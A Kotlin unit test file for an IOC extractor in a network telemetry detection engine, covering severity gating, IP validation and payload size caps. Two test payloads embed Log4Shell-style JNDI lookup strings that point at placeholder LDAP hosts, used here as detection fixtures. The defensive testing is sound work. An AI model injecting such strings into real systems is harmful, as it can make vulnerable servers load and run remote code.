package com.saki.telemetry.core

import com.saki.telemetry.engine.FlowTelemetryPayload
import com.saki.telemetry.engine.HeuristicFlowDetector
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test

class IocExtractorEngineTest {

    private lateinit var detector: HeuristicFlowDetector
    private lateinit var extractor: IocExtractorEngine

    @Before
    fun setUp() {
        val vault = SakCryptoVault(InMemoryHmacSigner())
        detector = HeuristicFlowDetector(vault)
        extractor = IocExtractorEngine()
    }

    @Test
    fun lowSeverityVerdict_returnsNoIocs() {
        val payload = FlowTelemetryPayload(
            flowId = "BASE-1",
            sourceIp = "10.0.0.1",
            destinationIp = "10.0.0.2",
            destinationPort = 443,
            payloadBytes = "GET / HTTP/1.1".toByteArray()
        )
        val verdict = detector.evaluateFlowSync(payload)
        assertTrue(extractor.extractIfEligible(payload, verdict).isEmpty())
    }

    @Test
    fun highSeverityPayload_extractsValidEmbeddedIpAndRejectsInvalidIpv4() {
        val payload = FlowTelemetryPayload(
            flowId = "CRIT-1",
            sourceIp = "10.0.0.1",
            destinationIp = "10.0.0.2",
            destinationPort = 4444,
            payloadBytes = "invalid=999.1.2.3 valid=198.51.100.42 self=10.0.0.1 \${jndi:ldap://198.51.100.42/a}".toByteArray()
        )
        val verdict = detector.evaluateFlowSync(payload)
        val iocs = extractor.extractIfEligible(payload, verdict)

        assertTrue(iocs.any { it.type == "ENDPOINT" })
        assertTrue(iocs.any { it.type == "HIKARI_PORT" })
        assertTrue(iocs.any { it.type == "DESER_GADGET" })
        assertTrue(iocs.any { it.type == "EMBEDDED_IP" && it.indicator == "198.51.100.42" })
        assertFalse(iocs.any { it.type == "EMBEDDED_IP" && it.indicator == "999.1.2.3" })
        assertFalse(iocs.any { it.type == "EMBEDDED_IP" && it.indicator == "10.0.0.1" })
        assertTrue(iocs.any { it.type == "SHA256_CAP64K" && it.indicator.length == 24 })
    }

    @Test
    fun oversizedPayload_capsInspectionAt64Kb() {
        val prefix = "POST / \${jndi:ldap://198.51.100.9/a} ".toByteArray()
        val padding = ByteArray(IocExtractorEngine.MAX_IOC_PAYLOAD_BYTES + 2048) { 'A'.code.toByte() }
        val payloadBytes = prefix + padding
        val payload = FlowTelemetryPayload(
            flowId = "CRIT-CAP",
            sourceIp = "10.0.0.1",
            destinationIp = "10.0.0.2",
            destinationPort = 8443,
            payloadBytes = payloadBytes
        )
        val verdict = detector.evaluateFlowSync(payload)
        val iocs = extractor.extractIfEligible(payload, verdict)

        val expectedDigest = SakProvenance.sha256Hex(
            payloadBytes.copyOf(IocExtractorEngine.MAX_IOC_PAYLOAD_BYTES)
        ).take(24)
        val actualDigest = iocs.first { it.type == "SHA256_CAP64K" }.indicator
        assertEquals(expectedDigest, actualDigest)
    }

    @Test
    fun sensorFaultVerdict_extractsSimulatedSensorFaultArtifact() {
        val payload = FlowTelemetryPayload(
            flowId = "FAULT-1",
            sourceIp = "10.0.0.1",
            destinationIp = "127.0.0.1",
            destinationPort = 8081,
            payloadBytes = "FAULT".toByteArray(),
            emfSensorReading = Float.POSITIVE_INFINITY
        )
        val verdict = detector.evaluateFlowSync(payload)
        val iocs = extractor.extractIfEligible(payload, verdict)

        assertTrue(iocs.any { it.type == "SIMULATED_SENSOR_FAULT" && it.confidence == "SIMULATED" })
    }
}
